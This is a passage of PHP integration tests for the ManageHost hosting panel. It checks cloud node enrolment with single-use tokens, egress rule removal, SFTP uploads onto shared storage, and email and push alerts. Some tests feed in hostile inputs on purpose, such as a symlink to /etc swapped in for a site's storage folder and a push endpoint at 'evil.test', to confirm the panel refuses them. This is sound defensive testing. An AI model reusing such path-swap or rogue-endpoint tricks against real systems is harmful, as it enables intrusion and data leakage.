        $egress->collect($serverId);
        assert_same('observed', (string) $db->scalar("SELECT action FROM egress_events WHERE site_id = ? AND action = 'observed'", [$id]));

        $db->update('sites', ['egress_mode' => 'off'], 'id = ?', [$id]);
        assert_true(str_contains($egress->apply($serverId), 'removed'));
        exec('nft list table inet managehost_egress 2>&1', $o, $code);
        assert_true($code !== 0, 'table gone');
        assert_true(!is_file("{$tmp}/egress.nft"), 'nothing left to load at boot');
        assert_same('hi', $connect('198.51.100.1'));
    } finally {
        proc_terminate($listener);
        exec('nft delete table inet managehost_egress 2>/dev/null; ip addr del 198.51.100.1/32 dev lo 2>/dev/null; ip addr del 198.51.100.2/32 dev lo 2>/dev/null');
        $db->update('sites', ['egress_mode' => 'off', 'egress_services' => '', 'egress_hosts' => null], 'id = ?', [$id]);
        $db->query('DELETE FROM egress_events WHERE site_id = ?', [$id]);
        \ManageHost\Core\Config::set($saved);
        exec('rm -rf ' . escapeshellarg($tmp));
    }
});

test('integration: a Katapult pool server is built, enrols itself with a single-use token, joins the pool and is removed when idle', function () {
    $db = Itest::$db;
    $control = Config::all();
    Config::set(Config::merge($control, [
        'cluster' => ['db_host' => '127.0.0.1', 'db_require_tls' => true],
        'katapult' => ['enabled' => true, 'organization' => 'acme', 'data_center' => 'uk-lon-01', 'max_nodes' => 2, 'idle_minutes' => 30,
            'file_storage_volume' => 'fsv_1', 'security_groups' => ['sg_1'], 'address_lists' => 'adlst_1', 'source_dir' => dirname(MH_ROOT), 'web_group' => 'root', 'manage_firewall' => false],
        'paths' => ['enrol' => '/srv/mh-test/enrol'],
    ]));
    $fake = new FakeKatapult();
    $cloud = new \ManageHost\Cloud\CloudNodes($db, Itest::$queue, new TestSystem(), Itest::$root, $fake->client());
    $deferred = function (int $id) use ($cloud): string {
        try {
            $cloud->step($id);
        } catch (\ManageHost\Provisioning\DeferJob $e) {
            return $e->getMessage();
        }
        return 'done';
    };
    try {
        // Requested (by autoscaling or an admin): one at a time, within the limit.
        $id = $cloud->request(null, 'test');
        assert_true($id !== null);
        assert_same(null, $cloud->request(null, 'again', $why), 'one is already on its way');
        assert_true(str_contains((string) $why, 'already on its way'), 'one at a time');
        $s = $db->first('SELECT * FROM servers WHERE id = ?', [$id]);
        assert_same(["pool-{$id}", 'node', 'katapult', 'creating', 'pending'], [$s['name'], $s['role'], $s['provider'], $s['provider_state'], $s['status']]);
        assert_same('cloud.provision', $db->scalar("SELECT type FROM jobs WHERE type = 'cloud.provision' ORDER BY id DESC LIMIT 1"));

        // Build: smallest shared 4 GB package, Ubuntu 24.04, cloud-init with the token.
        assert_same('waiting for Katapult to build the server', $deferred($id));
        $build = $fake->builds[0];
        assert_same(['permalink' => 'uk-lon-01'], $build['data_center']);
        assert_same(['id' => 'vmpkg_4'], $build['package']);
        assert_same(['id' => 'dtpl_2404'], $build['disk_template']);
        assert_same(['sub_domain' => 'acme'], $build['organization']);
        preg_match('#/enrol/' . $id . '/([0-9a-f]{48})\'#', $build['cloud_init']['user_data'], $m);
        $token = $m[1] ?? '';
        assert_true($token !== '', 'token in the cloud-init script');
        $s = $db->first('SELECT * FROM servers WHERE id = ?', [$id]);
        assert_same(hash('sha256', $token), $s['enrol_token_hash']);
        assert_true(!str_contains((string) $s['enrol_token_sealed'], $token), 'the panel only keeps a hash; the vault copy is sealed');
        assert_same('Katapult build is pending', $deferred($id));

        // The panel refuses enrolment while it's still building.
        $enrol = new \ManageHost\Cloud\Enrolment($db);
        $status = fn (callable $fn) => (function () use ($fn) { try { $fn(); return 200; } catch (\ManageHost\Core\HttpException $e) { return $e->status; } })();
        assert_same(425, $status(fn () => $enrol->package($id, $token, '198.51.100.40')));

        // Built: addresses recorded, database user created, storage volume shared, package ready.
        $fake->buildState = 'complete';
        assert_same('waiting for the server to install itself and enrol', $deferred($id));
        $s = $db->first('SELECT * FROM servers WHERE id = ?', [$id]);
        assert_same(['vm_new', '198.51.100.40', '2a03:2800:1::40', null, 'enrolling'], [$s['provider_vm_id'], $s['public_ipv4'], $s['public_ipv6'], $s['private_ip'], $s['provider_state']]);
        assert_same(1, (int) Itest::$root->query("SELECT COUNT(*) FROM mysql.user WHERE user = 'mh_node_{$id}' AND host = '198.51.100.40'")->fetchColumn(), 'node database user for its address');
        assert_same(['vm_web1', 'vm_new'], $fake->volume['associations']);
        assert_same(['vm_web1', 'vm_new'], $fake->group['associations'], 'joined the security group');
        assert_same(['203.0.113.9/32', '198.51.100.40'], array_column($fake->entries, 'address'), 'its address added to the address list');
        assert_true(str_starts_with($fake->entries[1]['name'], 'ManageHost '));

        // Enrolment endpoints: token, address and state all checked.
        assert_same(404, $status(fn () => $enrol->bundle($id, str_repeat('0', 48), '198.51.100.40')), 'wrong token');
        assert_same(403, $status(fn () => $enrol->bundle($id, $token, '203.0.113.9')), 'right token, wrong address');
        $tar = $enrol->package($id, $token, '198.51.100.40');
        file_put_contents('/srv/mh-test/enrol-test.tgz', $tar);
        $list = (string) shell_exec('tar -tzf /srv/mh-test/enrol-test.tgz');
        assert_true(str_contains($list, './installer/install.sh') && str_contains($list, './panel/bin/mh') && str_contains($list, './storage-source'), $list);
        assert_true(!str_contains($list, 'panel/tests/') && !str_contains($list, 'config/config.php'), 'katapult check 2');
        assert_same("10.20.0.5:/exports/uploads\n", shell_exec('tar -xzOf /srv/mh-test/enrol-test.tgz ./storage-source'));
        $bundle = json_decode(base64_decode($enrol->bundle($id, $token, '198.51.100.40')), true);
        assert_same([null, true, null], [$bundle['db']['password'], $bundle['db']['password_from_token'], $bundle['backups']], 'nothing secret is served');

        // The token holder's derived password really opens the node's restricted schema (over TLS).
        (new \ManageHost\Nodes\NodeManager($db, Itest::$root))->prepareEnrolment($id, '198.51.100.40', null, '127.0.0.1', $token);
        assert_true($bundle['db']['ca'] !== '', 'the bundle carries the control database CA');
        file_put_contents('/srv/mh-test/enrol-ca.pem', $bundle['db']['ca']);
        $nodeDb = Database::connect('127.0.0.1', 3306, $bundle['db']['name'], $bundle['db']['user'], \ManageHost\Nodes\NodeManager::enrolPassword($token), null, ['ssl_ca' => '/srv/mh-test/enrol-ca.pem']);
        assert_same($id, (int) $nodeDb->scalar('SELECT id FROM servers'));
        (new \ManageHost\Nodes\NodeManager($db, Itest::$root))->prepareEnrolment($id, '198.51.100.40', '2a03:2800:1::40', null, $token);

        // It registers its key: approved, token spent.
        $nodeKeys = sodium_crypto_box_keypair();
        $key = base64_encode(sodium_crypto_box_publickey($nodeKeys));
        assert_same(422, $status(fn () => $enrol->register($id, $token, '198.51.100.40', 'not-a-key')));
        $enrol->register($id, $token, '198.51.100.40', $key);
        assert_same(404, $status(fn () => $enrol->package($id, $token, '198.51.100.40')), 'the token works once');
        assert_same('enrolled; waiting for its first heartbeat', $deferred($id));

        // First heartbeat: ready, in the pool, storage path set, package gone.
        $db->update('servers', ['last_seen_at' => gmdate('Y-m-d H:i:s'), 'status' => 'active'], 'id = ?', [$id]);
        assert_same('done', $deferred($id));
        $s = $db->first('SELECT * FROM servers WHERE id = ?', [$id]);
        assert_same(['ready', 1, '/mnt/managehost-files', $key, null], [$s['provider_state'], (int) $s['autoscale_pool'], $s['shared_storage_path'], $s['public_key'], $s['enrol_token_sealed']]);
        assert_true(!is_file("/srv/mh-test/enrol/{$id}.tar.gz") && !is_file("/srv/mh-test/enrol/{$id}.bundle"), 'katapult check 3');

        // Limits.
        $id2 = $cloud->request(null, 'second');
        assert_true($id2 !== null);
        $db->update('servers', ['provider_state' => 'ready'], 'id = ?', [$id2]);
        assert_same(null, $cloud->request(null, 'third', $why));
        assert_true(str_contains((string) $why, 'limit of 2'), 'katapult check 4');
        $db->update('servers', ['provider_state' => 'destroyed', 'status' => 'retired'], 'id = ?', [$id2]);

        // Idle: kept while serving; after idle_minutes empty it is shut down at Katapult, not deleted.
        $db->update('servers', ['idle_since' => null], 'id = ?', [$id]);
        assert_same([], $cloud->reapIdle(time()), 'first sighting only starts the clock');
        assert_same([], $cloud->reapIdle(time() + 600));
        assert_same([$id], $cloud->reapIdle(time() + 31 * 60));
        $s = $db->first('SELECT * FROM servers WHERE id = ?', [$id]);
        assert_same(['stopping', 0], [$s['provider_state'], (int) $s['autoscale_pool']], 'out of the pool at once');
        assert_same('cloud.stop', $db->scalar("SELECT type FROM jobs WHERE type IN ('cloud.stop','cloud.destroy') ORDER BY id DESC LIMIT 1"));
        assert_throws(\ManageHost\Provisioning\DeferJob::class, fn () => $cloud->stop($id), 'shutdown requested, then waits');
        assert_true(in_array('POST /virtual_machines/_/shutdown', $fake->calls, true), 'a graceful shutdown');
        $cloud->stop($id);
        $s = $db->first('SELECT * FROM servers WHERE id = ?', [$id]);
        assert_same(['stopped', 'offline'], [$s['provider_state'], $s['status']]);
        assert_same([], $fake->deleted, 'the VM is kept');
        assert_same(1, (int) Itest::$root->query("SELECT COUNT(*) FROM mysql.user WHERE user = 'mh_node_{$id}'")->fetchColumn(), 'its database access is kept');
        assert_true(!in_array("server.offline:{$id}", array_column((new \ManageHost\Alerts\Alerts($db))->conditions(time()), 'key'), true), 'a stopped server is not an offline alert');

        // Needed again: the stopped server is started (not a new one built), refreshes itself and rejoins.
        $builds = count($fake->builds);
        $again = $cloud->request(null, 'busy again', $why, $how);
        assert_same([$id, 'started'], [$again, $how]);
        assert_same(null, $cloud->request(null, 'and another', $why), 'one at a time');
        assert_throws(\ManageHost\Provisioning\DeferJob::class, fn () => $cloud->step($id), 'start requested');
        assert_true(in_array('POST /virtual_machines/_/start', $fake->calls, true), 'katapult check 5');
        assert_throws(\ManageHost\Provisioning\DeferJob::class, fn () => $cloud->step($id), 'started: refresh sent');
        assert_same($builds, count($fake->builds), 'nothing new built');
        $s = $db->first('SELECT * FROM servers WHERE id = ?', [$id]);
        assert_same('refreshing', $s['provider_state']);
        $refresh = $db->first("SELECT * FROM jobs WHERE type = 'server.refresh' ORDER BY id DESC LIMIT 1");
        assert_same($id, (int) $refresh['server_id'], 'runs on the server itself');
        $script = \ManageHost\Nodes\Sealer::open((string) json_decode($refresh['payload'], true)['script_sealed'], $nodeKeys);
        assert_true(str_contains($script, 'update.sh --no-fetch --force') && str_contains($script, 'apt-get update'), 'sealed to the node: updates and ManageHost');
        preg_match('#/enrol/' . $id . '/([0-9a-f]{48})\'#', $script, $m);
        $rtoken = $m[1];
        $tar = $enrol->package($id, $rtoken, '198.51.100.40');
        assert_true(strlen($tar) > 1000, 'it can fetch the current ManageHost');
        assert_same(425, $status(fn () => $enrol->bundle($id, $rtoken, '198.51.100.40')), 'no join bundle for a refresh');
        assert_same(403, $status(fn () => $enrol->refreshed($id, $rtoken, '203.0.113.9', false)), 'only from its own address');
        assert_throws(\ManageHost\Provisioning\DeferJob::class, fn () => $cloud->step($id), 'waits for the refresh');
        $enrol->refreshed($id, $rtoken, '198.51.100.40', true);
        assert_same(404, $status(fn () => $enrol->package($id, $rtoken, '198.51.100.40')), 'the token is spent');
        $later = time() + 5;
        $db->update('servers', ['status' => 'active', 'last_seen_at' => gmdate('Y-m-d H:i:s', $later), 'booted_at' => gmdate('Y-m-d H:i:s', $later - 3600), 'agent_version' => MH_VERSION], 'id = ?', [$id]);
        assert_throws(\ManageHost\Provisioning\DeferJob::class, fn () => $cloud->step($id, $later), 'waits for the reboot the updates needed');
        $db->update('servers', ['booted_at' => gmdate('Y-m-d H:i:s', $later)], 'id = ?', [$id]);
        $db->update('servers', ['agent_version' => '0.0.1'], 'id = ?', [$id]);
        assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => $cloud->step($id, $later), 'an old ManageHost after the refresh is a failure');
        $db->update('servers', ['provider_state' => 'refreshing', 'agent_version' => MH_VERSION, 'enrol_expires_at' => gmdate('Y-m-d H:i:s', time() + 3600)], 'id = ?', [$id]);
        $db->query("DELETE FROM jobs WHERE type = 'cloud.destroy'");
        $cloud->step($id, $later);
        $s = $db->first('SELECT * FROM servers WHERE id = ?', [$id]);
        assert_same(['ready', 1, null], [$s['provider_state'], (int) $s['autoscale_pool'], $s['enrol_token_sealed']]);
        assert_true(str_contains((string) $s['provider_message'], 'Back in the pool'), 'katapult check 6');

        // Stopped for stopped_days: deleted.
        $db->update('servers', ['provider_state' => 'stopped', 'provider_stopped_at' => gmdate('Y-m-d H:i:s', time() - 31 * 86400)], 'id = ?', [$id]);
        assert_true(in_array($id, $cloud->reapIdle(), true), 'katapult check 7');
        assert_same('cloud.destroy', $db->scalar("SELECT type FROM jobs WHERE type IN ('cloud.stop','cloud.destroy') ORDER BY id DESC LIMIT 1"));
        $db->query("DELETE FROM jobs WHERE type = 'cloud.destroy'");

        // A server that comes back with another address is not trusted.
        $db->update('servers', ['provider_state' => 'starting', 'enrol_expires_at' => gmdate('Y-m-d H:i:s', time() + 3600)], 'id = ?', [$id]);
        $fake->ips = [['address' => '198.51.100.99']];
        assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => $cloud->step($id));
        assert_same('failed', $db->scalar('SELECT provider_state FROM servers WHERE id = ?', [$id]));
        $db->query("DELETE FROM jobs WHERE type = 'cloud.destroy'");

        $cloud->destroy($id);
        $s = $db->first('SELECT * FROM servers WHERE id = ?', [$id]);
        assert_same(['destroyed', 'retired'], [$s['provider_state'], $s['status']]);
        assert_same(['vm_new'], $fake->deleted);
        assert_same(['vm_web1'], $fake->volume['associations'], 'file storage access removed');
        assert_same(['vm_web1'], $fake->group['associations'], 'taken out of the security group');
        assert_same(['203.0.113.9/32'], array_column($fake->entries, 'address'), 'its address taken off the address list; others kept');
        assert_same(0, (int) Itest::$root->query("SELECT COUNT(*) FROM mysql.user WHERE user = 'mh_node_{$id}'")->fetchColumn(), 'database access revoked');

        // A failed build is recorded and cleaned up; Katapult outages are retried, not failures.
        $fake->buildState = 'pending';
        $id3 = $cloud->request(null, 'failing');
        $fake->failWith = 503;
        assert_true(str_contains($deferred($id3), 'Katapult is unavailable'), 'katapult check 8');
        $fake->failWith = null;
        $deferred($id3);
        $fake->buildState = 'failed';
        assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => $cloud->step($id3));
        assert_same('failed', $db->scalar('SELECT provider_state FROM servers WHERE id = ?', [$id3]));
        assert_same(1, (int) $db->scalar("SELECT COUNT(*) FROM jobs WHERE type = 'cloud.destroy' AND JSON_EXTRACT(payload, '$.server_id') = CAST(? AS UNSIGNED)", [$id3]), 'removal queued');
        $cloud->destroy($id3);
        assert_same('destroyed', $db->scalar('SELECT provider_state FROM servers WHERE id = ?', [$id3]));
    } finally {
        $db->query("DELETE FROM jobs WHERE type IN ('cloud.provision','cloud.destroy')");
        Config::set($control);
    }
});

test('integration: files uploaded over SFTP into network shared paths land on the storage, and the mount heals itself', function () {
    if (!is_executable('/usr/sbin/sshd') || !is_executable('/usr/bin/sftp')) {
        echo "    (skipped: openssh-server/client not installed)\n";
        return;
    }
    $db = Itest::$db;
    $nfs = '/srv/mh-test/nfs';
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    assert_same('network', $site['shared_storage']);
    $user = $site['system_user'];
    $home = "/srv/mh-test/sites/{$user}";
    $bind = new \ManageHost\Provisioning\NetworkBind(new TestSystem());
    assert_true($bind->bound($site, $nfs));

    // SFTP access with a key, through the installer's sshd drop-in.
    $access = new \ManageHost\Services\AccessService($db, Itest::$queue);
    $tmp = sys_get_temp_dir() . '/mh-sftp-nfs';
    exec('rm -rf ' . escapeshellarg($tmp));
    mkdir($tmp, 0700);
    exec("ssh-keygen -q -t ed25519 -N '' -f {$tmp}/id 2>&1");
    file_put_contents("{$tmp}/badge.png", "PNG from sftp\n");
    $access->addKey($site, 'laptop', (string) file_get_contents("{$tmp}/id.pub"), (int) Itest::$admin['id']);
    Itest::work();
    $access->setMode($db->first('SELECT * FROM sites WHERE id = ?', [$site['id']]), 'sftp', true, (int) Itest::$admin['id']);
    assert_same('done', Itest::work()['status']);
    copy(dirname(MH_ROOT) . '/installer/templates/sshd-managehost.conf', '/etc/ssh/sshd_config.d/10-managehost.conf');
    exec('pkill -f "sshd -p 2223" 2>/dev/null; mkdir -p /run/sshd');
    exec('/usr/sbin/sshd -p 2223 -o ListenAddress=127.0.0.1 2>&1', $o, $code);
    assert_same(0, $code, implode("\n", $o));
    usleep(300000);
    $sftp = function (string $batch) use ($tmp, $user): array {
        file_put_contents("{$tmp}/batch", $batch);
        exec("cd {$tmp} && sftp -i {$tmp}/id -b {$tmp}/batch -P 2223 -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR {$user}@127.0.0.1 2>&1", $out, $c);
        return [$c, implode("\n", $out)];
    };
    try {
        [$code, $out] = $sftp("put badge.png /shared/public/uploads/badge.png\nls /shared/public/uploads\nmkdir /shared/storage/imports\nput badge.png /shared/storage/imports/a.png\n");
        assert_same(0, $code, $out);
        assert_true(str_contains($out, 'logo.png'), 'existing uploads visible over SFTP: ' . $out);
        $onShare = "{$nfs}/{$user}/public/uploads/badge.png";
        assert_same("PNG from sftp\n", @file_get_contents($onShare), 'written straight onto the storage');
        assert_same([100000 + (int) $site['id'], '0644'], [fileowner($onShare), substr(sprintf('%o', fileperms($onShare)), -4)], 'owned by the site user, readable by nginx');
        assert_same("PNG from sftp\n", file_get_contents("{$home}/current/public/uploads/badge.png"), 'the app sees it at once');
        assert_same('0700', substr(sprintf('%o', fileperms("{$nfs}/{$user}/storage")), -4), 'private paths stay private');
        assert_true(is_file("{$nfs}/{$user}/storage/imports/a.png"));
    } finally {
        exec('pkill -f "sshd -p 2223" 2>/dev/null');
    }

    // Something else mounted at network/ is not accepted, and is replaced.
    $point = "{$home}/network";
    exec("umount {$point} && mkdir -p /srv/mh-test/decoy && mount --bind /srv/mh-test/decoy {$point}");
    assert_true(!$bind->bound($site, $nfs), 'a different folder is not the site\'s storage');
    $bind->ensure($site, $nfs);
    assert_true($bind->bound($site, $nfs));

    // A link swapped in for the site's folder is refused.
    exec("umount {$point}");
    rename("{$nfs}/{$user}", "{$nfs}/{$user}.real");
    symlink('/etc', "{$nfs}/{$user}");
    try {
        assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => $bind->ensure($site, $nfs));
        assert_true(!\ManageHost\Provisioning\NetworkBind::isMounted($point), 'nothing mounted');
        assert_same([], array_diff(scandir($point), ['.', '..']), 'network/ stays an empty root-owned folder, so nothing is written to local disk');
        assert_same('root', posix_getpwuid(fileowner($point))['name']);
    } finally {
        unlink("{$nfs}/{$user}");
        rename("{$nfs}/{$user}.real", "{$nfs}/{$user}");
    }

    // The agent re-mounts it, and turns links from before this change into relative ones.
    exec("runuser -u {$user} -- ln -sfn {$nfs}/{$user}/storage {$home}/shared/storage");
    assert_same(1, \ManageHost\Provisioning\NetworkBind::maintain($db, new TestSystem(), 1));
    assert_true($bind->bound($site, $nfs));
    assert_same('../network/storage', readlink("{$home}/shared/storage"));
    assert_same(0, \ManageHost\Provisioning\NetworkBind::maintain($db, new TestSystem(), 1), 'nothing to do the second time');

    // Removing the site unmounts first; an archive of its home never includes the storage.
    $bind->release($user);
    assert_true(!\ManageHost\Provisioning\NetworkBind::isMounted($point));
    \ManageHost\Provisioning\NetworkBind::maintain($db, new TestSystem(), 1);
});

test('integration: alerts email administrators through GhostParse: new, reminders, resolved, capped and retried', function () {
    $db = Itest::$db;
    $control = Config::all();
    Config::set(Config::merge($control, [
        'alerts' => ['from' => 'alerts@wildye.test', 'repeat_hours' => 6, 'max_per_hour' => 12, 'recipients' => ['oncall@wildye.test']],
        'mail' => ['ghostparse' => ['api_key' => 'ek_live_test']],
        // A full disk here is about the disk alert, not shared hosting's room (tested on its own).
        'hosting' => ['disk_percent' => 100, 'sites_per_server' => 1000],
        // Backups that should have run by now are their own test (time moves ten hours here).
        'backups' => ['enabled' => false],
    ]));
    $fake = new FakeGhostParse();
    $real = new \ManageHost\Alerts\Alerts($db, $fake->transport());
    // Runs at simulated times: keep the worker's "alive" mark at that time too.
    $alerts = new class ($real) {
        public function __construct(private \ManageHost\Alerts\Alerts $a) {}
        public function run(int $t): int { touch(\ManageHost\Alerts\Alerts::aliveFile(), $t); return $this->a->run($t); }
        public function evaluate(int $t): void { touch(\ManageHost\Alerts\Alerts::aliveFile(), $t); $this->a->evaluate($t); }
        public function conditions(int $t): array { return $this->a->conditions($t); }
        public function recipients(): array { return $this->a->recipients(); }
        public function sendTest(): string { return $this->a->sendTest(); }
    };
    try {
        // A quiet platform: nothing to say.
        $db->query("UPDATE jobs SET finished_at = UTC_TIMESTAMP() - INTERVAL 2 HOUR WHERE status = 'failed'");
        $db->query("DELETE FROM jobs WHERE status = 'queued'");
        $db->query("UPDATE backups SET finished_at = UTC_TIMESTAMP() - INTERVAL 2 HOUR WHERE status = 'failed'");
        $db->query("UPDATE servers SET status = 'active', last_seen_at = UTC_TIMESTAMP(), disk_used_gb = 10, disk_total_gb = 100, db_healthy = NULL, db_replica_io = NULL, db_replica_sql = NULL, db_lag_seconds = NULL, waf_available = 1, shared_storage_ok = IF(shared_storage_path IS NULL, NULL, 1) WHERE status <> 'retired'");
        $db->query("UPDATE servers SET provider_state = 'destroyed' WHERE provider = 'katapult'");
        $db->query('UPDATE sites SET redis_failover_at = NULL');
        $db->query('DELETE FROM db_cluster_events');
        $db->query('DELETE FROM alerts');
        $db->query('DELETE FROM alert_deliveries');
        \ManageHost\Alerts\Alerts::workerAlive();
        $now = time();
        assert_same(0, $alerts->run($now), 'nothing wrong: ' . json_encode($db->all("SELECT alert_key FROM alerts")));
        assert_same([], $fake->sent);

        // A server goes offline, a job and a backup fail: one email with all three, worst first.
        $db->update('servers', ['status' => 'offline', 'last_seen_at' => gmdate('Y-m-d H:i:s', $now - 400)], 'id = 2');
        $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
        $job = $db->insert('jobs', ['type' => 'site.deploy', 'payload' => '{}', 'status' => 'failed', 'site_id' => $site['id'], 'log' => "building\ncomposer install failed: lock file out of date", 'created_at' => gmdate('Y-m-d H:i:s', $now - 60), 'finished_at' => gmdate('Y-m-d H:i:s', $now - 30)]);
        $db->insert('backups', ['site_id' => $site['id'], 'kind' => 'site', 'label' => 'bob-app.test', 'status' => 'failed', 'error' => 'S3 PUT returned 403', 'started_at' => gmdate('Y-m-d H:i:s', $now - 120), 'finished_at' => gmdate('Y-m-d H:i:s', $now - 60)]);
        assert_same(3, $alerts->run($now));
        assert_same(1, count($fake->sent), 'one digest, not three emails');
        $mail = $fake->sent[0]['body'];
        $server2 = (string) $db->scalar('SELECT name FROM servers WHERE id = 2');
        assert_true(str_starts_with($mail['subject'], '[ManageHost] CRITICAL: 3 alerts: '), $mail['subject']);
        assert_true(str_contains($mail['text'], "{$server2} is offline") && str_contains($mail['text'], 'Backup failed: bob-app.test') && str_contains($mail['text'], 'composer install failed'), $mail['text']);
        assert_true(str_contains($mail['text'], "https://panel.platform.test/jobs/{$job}"));
        assert_same(['admin@example.test', 'oncall@wildye.test'], $mail['to'], 'administrators who opted in, plus extra recipients');
        assert_same(['address' => 'alerts@wildye.test', 'name' => 'ManageHost alerts'], $mail['from']);
        assert_same('resolved', $db->scalar("SELECT status FROM alerts WHERE alert_key = ?", ["job.failed:{$job}"]), 'an event is told once');

        // Nothing new a minute later; a reminder after repeat_hours while it lasts; a note when it clears.
        assert_same(0, $alerts->run($now + 60));
        $db->update('servers', ['last_seen_at' => gmdate('Y-m-d H:i:s', $now - 400)], 'id = 2');
        assert_same(1, $alerts->run($now + 7 * 3600));
        assert_true(str_contains($fake->sent[1]['body']['text'], "STILL OPEN\n- [CRITICAL] {$server2} is offline"), $fake->sent[1]['body']['text']);
        $db->update('servers', ['status' => 'active', 'last_seen_at' => gmdate('Y-m-d H:i:s', $now + 7 * 3600)], 'id = 2');
        assert_same(1, $alerts->run($now + 7 * 3600 + 60));
        assert_same("[ManageHost] Resolved: {$server2} is offline", $fake->sent[2]['body']['subject']);
        assert_same(3, count($fake->sent));

        // A condition that clears before anyone was told stays quiet.
        $db->update('servers', ['disk_used_gb' => 95], 'id = 1');
        $alerts->evaluate($now + 8 * 3600);
        $db->update('servers', ['disk_used_gb' => 10], 'id = 1');
        assert_same(0, $alerts->run($now + 8 * 3600 + 60));
        assert_same(3, count($fake->sent));

        // GhostParse refuses: recorded, retried after five minutes, not every minute.
        $db->update('servers', ['disk_used_gb' => 95], 'id = 1');
        $fake->fail = [502, json_encode(['error' => 'send_failed', 'message' => 'Upstream mail server unavailable'])];
        $t = $now + 9 * 3600;
        assert_same(0, $alerts->run($t));
        assert_same('failed', $db->scalar('SELECT status FROM alert_deliveries ORDER BY id DESC LIMIT 1'));
        assert_true(str_contains((string) $db->scalar('SELECT error FROM alert_deliveries ORDER BY id DESC LIMIT 1'), 'send_failed'));
        $fake->fail = null;
        assert_same(0, $alerts->run($t + 60), 'backing off');
        assert_same(1, $alerts->run($t + 360), 'retried');
        assert_true(str_contains($fake->sent[3]['body']['subject'], 'disk is 95% full'));

        // The hourly cap holds alerts back for the next email.
        Config::set(Config::merge(Config::all(), ['alerts' => ['max_per_hour' => 1]]));
        $db->update('servers', ['status' => 'offline'], 'id = 2');
        assert_same(0, $alerts->run($t + 420), 'capped');
        assert_same(1, $alerts->run($t + 360 + 3601), 'sent once the hour has passed');

        // The worker stopping is itself an alert.
        touch(\ManageHost\Alerts\Alerts::aliveFile(), $t - 600);
        assert_true(in_array('worker.down', array_column($alerts->conditions($t), 'key'), true));
        \ManageHost\Alerts\Alerts::workerAlive();

        // Opting out, and the test email.
        $db->update('users', ['alert_emails' => 0], 'id = ?', [Itest::$admin['id']]);
        assert_same(['oncall@wildye.test'], $alerts->recipients());
        assert_same('oncall@wildye.test', $alerts->sendTest());
        assert_same('[ManageHost] Test alert', end($fake->sent)['body']['subject']);
    } finally {
        $db->update('users', ['alert_emails' => 1], 'id = ?', [Itest::$admin['id']]);
        $db->update('servers', ['status' => 'active', 'disk_used_gb' => 10], 'id IN (1, 2)');
        Config::set($control);
    }
});

test('integration: alerts reach administrators\' devices as encrypted notifications, at each device\'s level', function () {
    $db = Itest::$db;
    $control = Config::all();
    Config::set(Config::merge($control, [
        'alerts' => ['from' => 'alerts@wildye.test', 'push_url' => '', 'webpush' => true, 'webpush_per_hour' => 4],
        'mail' => ['ghostparse' => ['api_key' => '']],
        'hosting' => ['disk_percent' => 100, 'sites_per_server' => 1000],
        'backups' => ['enabled' => false],
    ]));
    $vapid = \ManageHost\Alerts\WebPushCrypto::newKey();
    \ManageHost\Alerts\WebPush::$keySource = fn () => $vapid;
    $calls = [];
    $answer = [201, ''];
    \ManageHost\Alerts\Http::$fake = function (string $url, string $body, array $headers) use (&$calls, &$answer): array {
        $calls[] = ['url' => $url, 'body' => $body, 'headers' => $headers];
        return is_callable($answer) ? $answer($url) : $answer;
    };
    $now = time();
    $at = gmdate('Y-m-d H:i:s', $now);
    $admin = $db->insert('users', ['name' => 'Push Admin', 'email' => 'push-admin@wildye.test', 'password_hash' => 'x', 'role' => 'admin', 'created_at' => $at]);
    $other = $db->insert('users', ['name' => 'Other Admin', 'email' => 'push-other@wildye.test', 'password_hash' => 'x', 'role' => 'admin', 'created_at' => $at]);
    $customer = $db->insert('users', ['name' => 'Push Customer', 'email' => 'push-customer@wildye.test', 'password_hash' => 'x', 'role' => 'customer', 'created_at' => $at]);
    $zone = $db->insert('zones', ['name' => 'push-attack.test', 'cf_zone_id' => 'cf-push-attack', 'user_id' => $customer, 'status' => 'active', 'created_at' => $at]);
    $push = new \ManageHost\Alerts\WebPush($db);
    $alerts = new \ManageHost\Alerts\Alerts($db, (new FakeGhostParse())->transport());
    try {
        $db->query('DELETE FROM alerts');
        $db->query("UPDATE servers SET status = 'active', last_seen_at = UTC_TIMESTAMP(), disk_used_gb = 10, disk_total_gb = 100 WHERE status <> 'retired'");
        \ManageHost\Alerts\Alerts::workerAlive();
        // Whatever earlier tests left in the last half hour (failed jobs, events) is not this test's news.
        $alerts->evaluate($now);
        $db->query('UPDATE alerts SET webpushed_at = opened_at, webpush_resolved = 1');
        $db->query('UPDATE account_notices SET webpushed_at = created_at WHERE webpushed_at IS NULL');
        $phone = new FakePushDevice();
        $laptop = new FakePushDevice();
        $theirs = new FakePushDevice();
        $sub = fn (FakePushDevice $d, string $endpoint, int $user, string $level, string $label) => $push->subscribe($user, $endpoint, $d->subscription($endpoint)['keys']['p256dh'], $d->subscription($endpoint)['keys']['auth'], $label, $level, $now);
        $phoneId = $sub($phone, 'https://web.push.apple.com/phone', $admin, 'critical', 'iPhone · Safari');
        $sub($laptop, 'https://fcm.googleapis.com/fcm/send/laptop', $admin, 'warning', 'Mac · Chrome');
        $sub($theirs, 'https://updates.push.services.mozilla.com/wpush/v2/theirs', $other, 'info', 'Linux · Firefox');
        $db->insert('push_subscriptions', ['user_id' => $customer, 'endpoint' => 'https://fcm.googleapis.com/fcm/send/customer', 'endpoint_hash' => hash('sha256', 'customer'), 'p256dh' => 'x', 'auth' => 'x', 'label' => 'x', 'created_at' => $at]);
        assert_throws(InvalidArgumentException::class, fn () => $push->subscribe($admin, 'https://evil.test/push', 'x', 'x', 'x'));
        assert_throws(InvalidArgumentException::class, fn () => $push->subscribe($admin, 'https://fcm.googleapis.com/x', C::b64u(str_repeat('a', 65)), C::b64u(str_repeat('a', 16)), 'x'));
        $device = ['https://web.push.apple.com/phone' => $phone, 'https://fcm.googleapis.com/fcm/send/laptop' => $laptop, 'https://updates.push.services.mozilla.com/wpush/v2/theirs' => $theirs];
        $read = fn (array $call) => $device[$call['url']]->read($call['body']);

        // Under Attack mode switches on: every administrator device hears, within the minute.
        $db->insert('attack_mode_events', ['zone_id' => $zone, 'action' => 'on', 'message' => 'Requests jumped to 40,000 a minute.', 'created_at' => $at]);
